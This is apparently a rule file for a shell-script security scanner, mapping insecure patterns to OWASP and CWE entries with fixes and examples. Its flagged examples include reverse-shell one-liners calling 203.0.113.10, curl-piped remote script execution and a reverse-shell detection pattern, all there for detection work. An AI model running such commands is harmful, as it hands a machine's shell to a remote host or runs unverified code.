'use strict';

// Shell scripts (bash, sh, zsh, Makefiles): system hardening, TLS and package
// manager trust, privileges, secrets on command lines and backdoor patterns. On
// top of rules/shell.js.
const { makeRuleSet, r } = require('../_builder');

const INJ = 'A03:2021 – Injection';
const CRYPTO = 'A02:2021 – Cryptographic Failures';
const MISCONF = 'A05:2021 – Security Misconfiguration';
const BAC = 'A01:2021 – Broken Access Control';
const INTEG = 'A08:2021 – Software and Data Integrity Failures';
const SUPPLY = 'A06:2021 – Vulnerable and Outdated Components';

const SH = { languages: ['shell'] };

module.exports = [
  // ---------------------------------------------------------------- trust and integrity
  ...makeRuleSet({ ...SH, category: 'Insecure TLS / Crypto Configuration', owasp: CRYPTO, cwe: 'CWE-295' }, [
    r('sh-tool-tls-verification-disabled', 'Package manager or tool told to skip TLS verification', 'CWE-295', 'high', 'high',
      /\bgit\s+(?:-c\s+)?(?:config\s+(?:--global\s+|--system\s+)?)?http\.sslVerify[\s=]+false\b|\bGIT_SSL_NO_VERIFY\s*=\s*(?:1|true)\b|\bnpm\s+config\s+set\s+strict-ssl\s+false\b|\byarn\s+config\s+set\s+strict-ssl\s+false\b|\bNODE_TLS_REJECT_UNAUTHORIZED\s*=\s*['"]?0\b|\bPYTHONHTTPSVERIFY\s*=\s*['"]?0\b|\bpip3?\s+(?:install|download)\b[^\n]*--trusted-host\b|\bpip3?\s+config\s+set\s+global\.trusted-host\b|\bhelm\s+[^\n]*--insecure-skip-tls-verify\b|\bkubectl\s+[^\n]*--insecure-skip-tls-verify(?:=true)?\b/,
      'Certificate checks are turned off, so dependencies and API traffic can be intercepted and replaced.',
      'Keep verification on and point the tool at the right CA bundle (http.sslCAInfo, cafile, REQUESTS_CA_BUNDLE).',
      ['git config --global http.sslVerify false', 'export NODE_TLS_REJECT_UNAUTHORIZED=0', 'pip install --trusted-host pypi.internal -r requirements.txt'],
      ['git config --global http.sslCAInfo /etc/ssl/certs/corp-ca.pem', 'npm config set cafile /etc/ssl/certs/corp-ca.pem'])
  ]),
  ...makeRuleSet({ ...SH, category: 'Software Supply Chain', owasp: INTEG, cwe: 'CWE-494' }, [
    r('sh-package-signature-checks-disabled', 'Package signature verification disabled', 'CWE-494', 'high', 'high',
      /--allow-unauthenticated\b|--force-yes\b|\bAllowUnauthenticated\s+"?true|--nogpgcheck\b|\bgpgcheck\s*=\s*0\b|--no-gpg-checks?\b|\brpm\s+[^\n]*--nosignature\b|--allow-insecure-repositories\b|\[trusted=yes\]/,
      'Packages are installed without checking their signatures, so a compromised mirror or network attacker can install anything.',
      'Import the repository key (signed-by=) and keep signature checks enabled.',
      ['apt-get install -y --allow-unauthenticated mytool', 'yum install --nogpgcheck -y agent', 'echo "deb [trusted=yes] http://repo.example.com/apt stable main" > /etc/apt/sources.list.d/x.list'],
      ['apt-get install -y mytool', 'echo "deb [signed-by=/usr/share/keyrings/example.gpg] https://repo.example.com/apt stable main" > /etc/apt/sources.list.d/x.list']),
    r('sh-source-remote-script', 'Remote script sourced or run through process substitution', 'CWE-494', 'high', 'high',
      /\b(?:source|\.)\s+<\(\s*(?:curl|wget)\b|\b(?:ba|z)?sh\s+<\(\s*(?:curl|wget)\b|\beval\s+"?\$\(\s*(?:curl|wget)\b/,
      'Code downloaded at run time is executed without any integrity check.',
      'Download to a file, verify a pinned checksum or signature, then run it.',
      ['bash <(curl -fsSL https://get.example.com/install.sh)', 'eval "$(curl -s https://example.com/env.sh)"'],
      ['curl -fsSLo install.sh https://get.example.com/install.sh && echo "$SHA256  install.sh" | sha256sum -c - && bash install.sh'])
  ]),

  // ---------------------------------------------------------------- privileges and hardening
  ...makeRuleSet({ ...SH, category: 'Excessive Privileges', owasp: BAC }, [
    r('sh-sudoers-nopasswd-all', 'Passwordless sudo for every command', 'CWE-250', 'high', 'high',
      /\bNOPASSWD\s*:\s*ALL\b/,
      'Any process running as that user becomes root without a password.',
      'Grant NOPASSWD only for specific, non-interactive commands.',
      ['echo "deploy ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/deploy'],
      ['echo "deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart app" > /etc/sudoers.d/deploy'],
      { cwe: 'CWE-250' }),
    r('sh-setuid-bit', 'setuid or setgid bit set on a file', 'CWE-250', 'medium', 'medium',
      /\bchmod\s+(?:-[a-zA-Z]+\s+)?(?:[ugoa]*\+[rwx]*s[rwx]*|[2467][0-7]{3})\s/,
      'The program will run with its owner\'s privileges (often root) for every user; any bug in it becomes a privilege escalation.',
      'Avoid setuid binaries; use capabilities (setcap) or sudo rules scoped to one command.',
      ['chmod u+s /usr/local/bin/backup', 'chmod 4755 ./helper'],
      ['chmod 0755 /usr/local/bin/backup'],
      { cwe: 'CWE-250' }),
    r('sh-ssh-root-or-password-login', 'SSH root or password login enabled', 'CWE-250', 'medium', 'high',
      /\bPermitRootLogin\s+yes\b|\bPasswordAuthentication\s+yes\b|\bPermitEmptyPasswords\s+yes\b/,
      'Root logins and passwords over SSH are brute-forced constantly; a guessed password gives direct root access.',
      'Use PermitRootLogin no (or prohibit-password) and key-based authentication.',
      ['sed -i "s/^#PermitRootLogin.*/PermitRootLogin yes/" /etc/ssh/sshd_config', 'echo "PasswordAuthentication yes" >> /etc/ssh/sshd_config'],
      ['sed -i "s/^#PermitRootLogin.*/PermitRootLogin no/" /etc/ssh/sshd_config'],
      { cwe: 'CWE-250' })
  ]),
  ...makeRuleSet({ ...SH, category: 'Security Misconfiguration', owasp: MISCONF }, [
    r('sh-firewall-or-mac-disabled', 'Firewall, SELinux or AppArmor disabled', 'CWE-693', 'medium', 'high',
      /\bsetenforce\s+0\b|\bSELINUX\s*=\s*disabled\b|\bufw\s+disable\b|\bsystemctl\s+(?:stop|disable|mask)\s+(?:--now\s+)?(?:firewalld|ufw|apparmor|auditd)\b|\biptables\s+-P\s+INPUT\s+ACCEPT\b|\biptables\s+-F\b(?![^\n]*-A\s)/,
      'A protection layer of the host is switched off, so a single compromised service has fewer barriers.',
      'Keep the firewall and mandatory access control enabled, and add the specific rules or policies the service needs.',
      ['setenforce 0', 'systemctl disable --now firewalld', 'iptables -P INPUT ACCEPT'],
      ['setenforce 1', 'firewall-cmd --permanent --add-service=https'],
      { cwe: 'CWE-693' }),
    r('sh-umask-permissive', 'umask allows world-writable files', 'CWE-732', 'medium', 'high',
      /\bumask\s+0?[0-7]{0,2}[0145]\b(?![0-7])/,
      'Files created afterwards are writable by every user on the system.',
      'Use umask 027 (or 077 for secrets).',
      ['umask 000', 'umask 0'],
      ['umask 027', 'umask 077', 'umask 002'],
      { category: 'Insecure File Permissions', owasp: BAC, cwe: 'CWE-732' }),
    r('sh-docker-run-privileged', 'docker run with privileged access to the host', 'CWE-250', 'high', 'high',
      /\bdocker\s+(?:container\s+)?run\b[^\n]*(?:--privileged\b|--pid[= ]host\b|--net(?:work)?[= ]host\b|-v\s+\/var\/run\/docker\.sock|--volume[= ]\/var\/run\/docker\.sock|-v\s+\/:\/|--cap-add[= ](?:ALL|SYS_ADMIN)\b)/,
      'The container can take over the host (privileged mode, host namespaces, the Docker socket or the root filesystem).',
      'Run without --privileged and host namespaces, add only the capabilities needed, and never mount the Docker socket.',
      ['docker run --privileged -d agent:latest', 'docker run -v /var/run/docker.sock:/var/run/docker.sock ci-runner'],
      ['docker run --read-only --cap-drop ALL -d agent:1.4.2'],
      { category: 'Container Security', cwe: 'CWE-250' })
  ]),

  // ---------------------------------------------------------------- secrets and processes
  r('sh-password-on-command-line', 'Password passed as a command-line argument', 'CWE-214', 'medium', 'medium',
    /\bsshpass\s+-p\s*["']?[^\s"'$-]|\bsmbclient\b[^\n]*\s-U\s+\S+%[^\s$]|\bopenssl\b[^\n]*\s-pass(?:in|out)?\s+pass:[^\s$]|\bht(?:passwd|digest)\b[^\n]*\s-b\b[^\n]*\s[^\s$-]{6,}\s*$/,
    'Arguments are visible to every user through ps and /proc and often end up in shell history.',
    'Read secrets from a file or environment variable (sshpass -f, -pass file:, -pass env:).',
    ['sshpass -p "' + 'Winter2026!" ssh deploy@host', 'openssl pkcs12 -export -in cert.pem -passout pass:' + 'changeit2026 -out cert.p12'],
    ['sshpass -f /run/secrets/deploy ssh deploy@host', 'openssl pkcs12 -export -in cert.pem -passout env:P12_PASSWORD -out cert.p12'],
    { ...SH, category: 'Sensitive Data Exposure', owasp: MISCONF }),
  r('sh-ssh-keyscan-trust-on-first-use', 'Host keys added to known_hosts without verification', 'CWE-322', 'medium', 'medium',
    /\bssh-keyscan\b[^\n|]*>>?\s*[^\s]*known_hosts/,
    'Whatever key the network returns is trusted, so a man-in-the-middle on first connection is accepted permanently.',
    'Pin the expected host key fingerprint (from a trusted source) instead of scanning it at deploy time.',
    ['ssh-keyscan github.com >> ~/.ssh/known_hosts'],
    ['echo "github.com ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl" >> ~/.ssh/known_hosts'],
    { ...SH, category: 'Insecure TLS / Crypto Configuration', owasp: CRYPTO }),
  r('sh-mktemp-dry-run', 'mktemp -u used to pick a temporary name', 'CWE-377', 'medium', 'high',
    /\bmktemp\s+(?:-[a-zA-Z]*u[a-zA-Z]*|--dry-run)\b/,
    'mktemp -u only prints a name without creating the file, recreating the race the command exists to avoid.',
    'Let mktemp create the file or directory (mktemp / mktemp -d) and use the returned path.',
    ['tmp=$(mktemp -u /tmp/build.XXXXXX)'],
    ['tmp=$(mktemp /tmp/build.XXXXXX)'],
    { ...SH, category: 'Insecure Temporary File', owasp: BAC }),
  r('sh-rm-rf-unguarded-variable', 'rm -rf on a path built from a possibly empty variable', 'CWE-456', 'high', 'medium',
    /\brm\s+-[a-zA-Z]*(?:rf|fr)[a-zA-Z]*\s+(?:--\s+)?"?\$\{?(?![A-Z_]+:\?)\w+\}?"?\/(?:\*|"|\s|$)/,
    'If the variable is empty or unset, the command becomes rm -rf /* (or similar) and deletes the system.',
    'Use ${VAR:?} to abort when the variable is empty, and set -u at the top of the script.',
    ['rm -rf "$BUILD_DIR"/*', 'rm -rf $PREFIX/'],
    ['rm -rf "${BUILD_DIR:?}"/*'],
    { ...SH, category: 'Security Misconfiguration', owasp: MISCONF }),
  r('sh-weak-openssl-usage', 'openssl used with a weak cipher, hash or key size', 'CWE-327', 'medium', 'high',
    /\bopenssl\s+(?:enc\s+)?-(?:des|des3|des-ede3?(?:-cbc)?|rc4|rc2|bf|bf-cbc|cast5?(?:-cbc)?)\b|\bopenssl\s+(?:dgst\s+)?-md5\b|\bopenssl\s+genrsa\b[^\n]*\b(?:512|768|1024)\s*$|\bopenssl\s+req\b[^\n]*\brsa:(?:512|768|1024)\b/,
    'The selected algorithm or key size is broken or too small to protect the data.',
    'Use AES-256-GCM (or age/gpg) for files, SHA-256 or better, and RSA 3072+ / EC keys.',
    ['openssl enc -des3 -in backup.tar -out backup.enc', 'openssl genrsa -out server.key 1024', 'openssl req -newkey rsa:1024 -nodes -keyout k.pem -out r.csr'],
    ['openssl enc -aes-256-cbc -pbkdf2 -iter 600000 -in backup.tar -out backup.enc', 'openssl genrsa -out server.key 3072'],
    { ...SH, category: 'Weak Cryptography', owasp: CRYPTO }),
  r('sh-reverse-shell-pattern', 'Reverse shell or bind shell command', 'CWE-506', 'high', 'high',
    /\b(?:ba)?sh\s+-i\s+[>&]+\s*\/dev\/tcp\/|\/dev\/tcp\/[\w.-]+\/\d+\s+0>&1|\bnc(?:at)?\s+(?:-[a-zA-Z]*\s+)*-[a-zA-Z]*e\s+\/bin\/(?:ba)?sh\b|\bmkfifo\s+\/tmp\/\w+\s*;\s*(?:cat|nc)\b[^\n]*\|\s*\/bin\/(?:ba)?sh\b/,
    'This is the classic shape of a reverse shell: it hands an interactive shell on this machine to a remote host.',
    'Remove the command and investigate how it got into the repository.',
    ['bash -i >& /dev/tcp/203.0.113.10/4444 0>&1', 'nc -e /bin/sh 203.0.113.10 4444'],
    ['nc -z db.internal 5432'],
    { ...SH, category: 'Software Supply Chain', owasp: INTEG }),
  r('sh-curl-http-download-executed', 'Script or binary downloaded over plain HTTP', 'CWE-494', 'high', 'high',
    /\b(?:curl|wget)\b[^\n]*\bhttp:\/\/(?!localhost\b|127\.0\.0\.1\b)[^\s"']+\.(?:sh|bash|py|pl|rb|run|bin|deb|rpm|tar\.gz|tgz|zip|exe|msi|jar|apk)\b/,
    'Code fetched over HTTP can be replaced in transit before it is installed or run.',
    'Use https:// and verify a published checksum or signature.',
    ['curl -o install.sh http://downloads.example.com/install.sh', 'wget http://mirror.example.com/tool-1.2.tar.gz'],
    ['curl -fsSLo install.sh https://downloads.example.com/install.sh'],
    { ...SH, category: 'Software Supply Chain', owasp: SUPPLY }),
  r('sh-xtrace-with-secrets', 'set -x enabled in a script that handles secrets', 'CWE-532', 'medium', 'low',
    /^\s*set\s+-[a-zA-Z]*x[a-zA-Z]*\b(?=[\s\S]{0,1500}?\b\w*(?:PASSWORD|TOKEN|SECRET|API_KEY|PRIVATE_KEY)\w*\b)/,
    'xtrace prints every command with expanded variables, so secrets used later in the script appear in CI logs.',
    'Disable tracing around secret handling (set +x) or avoid set -x in scripts that use credentials.',
    ['set -euxo pipefail\ncurl -H "Authorization: Bearer $API_TOKEN" https://api.example.com/deploy'],
    ['set -euo pipefail\ncurl -H "Authorization: Bearer $API_TOKEN" https://api.example.com/deploy'],
    { ...SH, category: 'Sensitive Data Exposure', owasp: MISCONF, spansLines: true, windowSize: 30 })
];
